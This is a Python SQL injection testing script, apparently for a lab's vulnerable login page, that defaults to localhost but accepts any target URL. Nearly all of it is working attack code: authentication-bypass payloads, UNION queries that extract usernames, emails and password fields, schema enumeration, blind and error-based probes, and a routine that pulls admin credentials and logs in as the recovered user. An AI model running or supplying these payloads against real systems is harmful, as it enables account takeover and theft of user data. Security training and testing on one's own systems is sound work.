#!/usr/bin/env python3
"""
SQL Injection Testing Script for Vulnerable Web Application
==========================================================
This script demonstrates various SQL injection attacks against the vulnerable login page.

WARNING: This is for educational purposes only!
"""

import requests
import json
import re
import time
import hashlib
from urllib.parse import urlencode

class SQLInjectionTester:
    def __init__(self, target_url="http://127.0.0.1:5000"):
        self.target_url = target_url
        self.login_url = f"{target_url}/login"
        self.session = requests.Session()
        
    def print_header(self, title):
        """Print formatted section header"""
        print("\n" + "=" * 60)
        print(f"🔍 {title}")
        print("=" * 60)
        
    def print_success(self, message):
        """Print success message"""
        print(f"✅ {message}")
        
    def print_error(self, message):
        """Print error message"""
        print(f"❌ {message}")
        
    def print_info(self, message):
        """Print info message"""
        print(f"ℹ️  {message}")
        
    def test_basic_sqli_bypass(self):
        """Test basic SQL injection authentication bypass"""
        self.print_header("BASIC SQL INJECTION AUTHENTICATION BYPASS")
        
        # Common SQL injection payloads for authentication bypass
        payloads = [
            "admin' OR '1'='1",
            "admin' OR '1'='1' --",
            "admin' OR '1'='1' #",
            "admin'/**/OR/**/'1'='1",
            "' OR 1=1 --",
            "' OR 'a'='a",
            "admin' OR 'x'='x",
            "' UNION SELECT 1,1,1 --"
        ]
        
        for payload in payloads:
            try:
                data = {
                    'username': payload,
                    'password': 'anypassword'
                }
                
                response = self.session.post(self.login_url, data=data)
                
                # Check if login was successful (redirects or shows success message)
                if response.status_code == 302 or "Login successful" in response.text or "Welcome back" in response.text:
                    self.print_success(f"Authentication bypass successful with payload: {payload}")
                    
                    # Follow redirect if any
                    if response.status_code == 302:
                        redirect_response = self.session.get(f"{self.target_url}/")
                        if "Welcome back" in redirect_response.text:
                            self.print_info("Successfully logged in - found welcome message")
                    return True
                else:
                    self.print_error(f"Failed with payload: {payload}")
                    
            except Exception as e:
                self.print_error(f"Error with payload '{payload}': {e}")
                
        return False
    
    def test_union_based_sqli(self):
        """Test UNION-based SQL injection to extract data"""
        self.print_header("UNION-BASED SQL INJECTION - DATA EXTRACTION")
        
        # First, determine number of columns
        self.print_info("Determining number of columns...")
        
        column_payloads = [
            "admin' UNION SELECT NULL --",
            "admin' UNION SELECT NULL,NULL --",
            "admin' UNION SELECT NULL,NULL,NULL --",
            "admin' UNION SELECT NULL,NULL,NULL,NULL --",
            "admin' UNION SELECT NULL,NULL,NULL,NULL,NULL --"
        ]
        
        columns_found = 0
        for i, payload in enumerate(column_payloads, 1):
            try:
                data = {
                    'username': payload,
                    'password': 'test'
                }
                response = self.session.post(self.login_url, data=data)
                
                if "Invalid credentials" not in response.text or response.status_code == 302:
                    columns_found = i
                    self.print_success(f"Found {i} columns in the query")
                    break
                    
            except Exception as e:
                self.print_error(f"Error testing columns: {e}")
        
        if columns_found >= 3:
            self.print_info("Attempting to extract user data...")
            
            # Extract user data using UNION injection
            extraction_payloads = [
                f"admin' UNION SELECT id,username,email FROM users --",
                f"admin' UNION SELECT username,email,password FROM users --",
                f"admin' UNION SELECT id,username,is_admin FROM users --",
                f"admin' UNION SELECT username,email,CAST(is_admin AS TEXT) FROM users --"
            ]
            
            for payload in extraction_payloads:
                try:
                    data = {
                        'username': payload,
                        'password': 'test'
                    }
                    response = self.session.post(self.login_url, data=data)
                    self.print_info(f"Tested payload: {payload}")
                    
                    # Look for potential data leakage in response
                    if "@" in response.text:  # Email patterns
                        self.print_success("Potential email data found in response")
                    
                except Exception as e:
                    self.print_error(f"Error with extraction payload: {e}")
    
    def test_database_enumeration(self):
        """Test database structure enumeration"""
        self.print_header("DATABASE STRUCTURE ENUMERATION")
        
        # SQLite system tables
        system_queries = [
            "admin' UNION SELECT name,'table','info' FROM sqlite_master WHERE type='table' --",
            "admin' UNION SELECT sql,'schema','info' FROM sqlite_master WHERE type='table' --",
            "admin' UNION SELECT name,type,sql FROM sqlite_master --"
        ]
        
        self.print_info("Attempting to enumerate database tables...")
        
        for query in system_queries:
            try:
                data = {
                    'username': query,
                    'password': 'test'
                }
                response = self.session.post(self.login_url, data=data)
                
                # Check for table names in response
                if any(table in response.text.lower() for table in ['users', 'posts', 'sqlite']):
                    self.print_success(f"Database enumeration successful with: {query}")
                else:
                    self.print_info(f"Tested: {query}")
                    
            except Exception as e:
                self.print_error(f"Error with enumeration: {e}")
    
    def test_error_based_sqli(self):
        """Test error-based SQL injection"""
        self.print_header("ERROR-BASED SQL INJECTION")
        
        error_payloads = [
            "admin' AND (SELECT COUNT(*) FROM users) > 0 --",
            "admin' AND (SELECT LENGTH(username) FROM users WHERE id=1) > 0 --",
            "admin' AND (SELECT CASE WHEN (1=1) THEN 1 ELSE 1/0 END) --",
            "admin' AND (SELECT CASE WHEN (SELECT COUNT(*) FROM users) > 0 THEN 1 ELSE 1/0 END) --"
        ]
        
        for payload in error_payloads:
            try:
                data = {
                    'username': payload,
                    'password': 'test'
                }
                response = self.session.post(self.login_url, data=data)
                
                # Look for SQL errors or different responses
                if "error" in response.text.lower() or "exception" in response.text.lower():
                    self.print_success(f"Error-based injection triggered: {payload}")
                elif response.status_code == 302:
                    self.print_success(f"Successful condition detected: {payload}")
                else:
                    self.print_info(f"Tested: {payload}")
                    
            except Exception as e:
                self.print_error(f"Error testing payload: {e}")
    
    def test_blind_sqli(self):
        """Test blind SQL injection"""
        self.print_header("BLIND SQL INJECTION")
        
        self.print_info("Testing boolean-based blind SQL injection...")
        
        # Boolean-based blind SQL injection
        blind_payloads = [
            ("admin' AND 1=1 --", "admin' AND 1=2 --"),  # True vs False
            ("admin' AND (SELECT COUNT(*) FROM users) > 0 --", "admin' AND (SELECT COUNT(*) FROM users) < 0 --"),
            ("admin' AND LENGTH((SELECT username FROM users WHERE id=1)) > 0 --", 
             "admin' AND LENGTH((SELECT username FROM users WHERE id=1)) < 0 --")
        ]
        
        for true_payload, false_payload in blind_payloads:
            try:
                # Test true condition
                data_true = {'username': true_payload, 'password': 'test'}
                response_true = self.session.post(self.login_url, data=data_true)
                
                # Test false condition  
                data_false = {'username': false_payload, 'password': 'test'}
                response_false = self.session.post(self.login_url, data=data_false)
                
                # Compare responses
                if response_true.text != response_false.text or response_true.status_code != response_false.status_code:
                    self.print_success(f"Blind SQL injection detected - responses differ")
                    self.print_info(f"True condition: {true_payload}")
                    self.print_info(f"False condition: {false_payload}")
                else:
                    self.print_info(f"No difference detected for: {true_payload}")
                    
            except Exception as e:
                self.print_error(f"Error testing blind SQL injection: {e}")
    
    def extract_user_data(self):
        """Advanced user data extraction"""
        self.print_header("ADVANCED USER DATA EXTRACTION")
        
        # Try to extract specific user information
        self.print_info("Attempting to extract admin credentials...")
        
        extraction_attempts = [
            # Try to extract admin username and password hash
            "admin' UNION SELECT username,password,email FROM users WHERE is_admin=1 --",
            "admin' UNION SELECT id,username,password FROM users WHERE username='admin' --",
            # Try to extract all users
            "admin' UNION SELECT username,email,CAST(is_admin AS TEXT) FROM users --",
            # Try to get user count
            "admin' UNION SELECT CAST(COUNT(*) AS TEXT),'users','total' FROM users --"
        ]
        
        extracted_data = []
        
        for payload in extraction_attempts:
            try:
                data = {
                    'username': payload,
                    'password': 'test'
                }
                response = self.session.post(self.login_url, data=data)
                
                # Look for potential extracted data
                if response.status_code == 302:
                    self.print_success(f"Successful extraction attempt: {payload}")
                    
                    # Follow redirect to see if we got logged in as someone
                    redirect_response = self.session.get(f"{self.target_url}/")
                    if "Welcome back" in redirect_response.text:
                        # Extract username from welcome message
                        username_match = re.search(r"Welcome back, ([^!]+)!", redirect_response.text)
                        if username_match:
                            extracted_username = username_match.group(1)
                            self.print_success(f"Extracted and logged in as: {extracted_username}")
                            extracted_data.append(extracted_username)
                
            except Exception as e:
                self.print_error(f"Error in extraction: {e}")
        
        return extracted_data
    
    def test_time_based_sqli(self):
        """Test time-based SQL injection"""
        self.print_header("TIME-BASED SQL INJECTION")
        
        # SQLite doesn't have SLEEP function, but we can use other methods
        time_payloads = [
            "admin' AND (SELECT COUNT(*) FROM users WHERE username LIKE '%a%') AND (SELECT COUNT(*) FROM users) --",
            "admin' AND (SELECT CASE WHEN (1=1) THEN (SELECT COUNT(*) FROM users) ELSE 0 END) --"
        ]
        
        self.print_info("Testing time-based SQL injection (limited in SQLite)...")
        
        for payload in time_payloads:
            try:
                start_time = time.time()
                data = {
                    'username': payload,
                    'password': 'test'
                }
                response = self.session.post(self.login_url, data=data)
                end_time = time.time()
                
                response_time = end_time - start_time
                self.print_info(f"Payload: {payload}")
                self.print_info(f"Response time: {response_time:.2f} seconds")
                
            except Exception as e:
                self.print_error(f"Error testing time-based injection: {e}")
    
    def run_comprehensive_test(self):
        """Run all SQL injection tests"""
        print("🚀 STARTING COMPREHENSIVE SQL INJECTION TESTING")
        print("=" * 60)
        print(f"Target URL: {self.target_url}")
        print(f"Login URL: {self.login_url}")
        
        # Check if target is accessible
        try:
            response = self.session.get(self.target_url)
            if response.status_code != 200:
                self.print_error(f"Cannot access target URL: {self.target_url}")
                return
        except Exception as e:
            self.print_error(f"Cannot connect to target: {e}")
            return
        
        # Run all tests
        tests = [
            self.test_basic_sqli_bypass,
            self.test_union_based_sqli,
            self.test_database_enumeration,
            self.test_error_based_sqli,
            self.test_blind_sqli,
            self.extract_user_data,
            self.test_time_based_sqli
        ]
        
        results = {}
        
        for test in tests:
            try:
                print(f"\n{'='*60}")
                print(f"Running: {test.__name__}")
                result = test()
                results[test.__name__] = result
            except Exception as e:
                self.print_error(f"Test {test.__name__} failed: {e}")
                results[test.__name__] = False
        
        # Summary
        self.print_header("TEST SUMMARY")
        for test_name, result in results.items():
            status = "✅ PASSED" if result else "❌ FAILED" if result is False else "ℹ️  COMPLETED"
            print(f"{test_name}: {status}")

def main():
    """Main function"""
    import sys
    
    target_url = "http://127.0.0.1:5000"
    if len(sys.argv) > 1:
        target_url = sys.argv[1]
    
    tester = SQLInjectionTester(target_url)
    tester.run_comprehensive_test()

if __name__ == "__main__":
    main()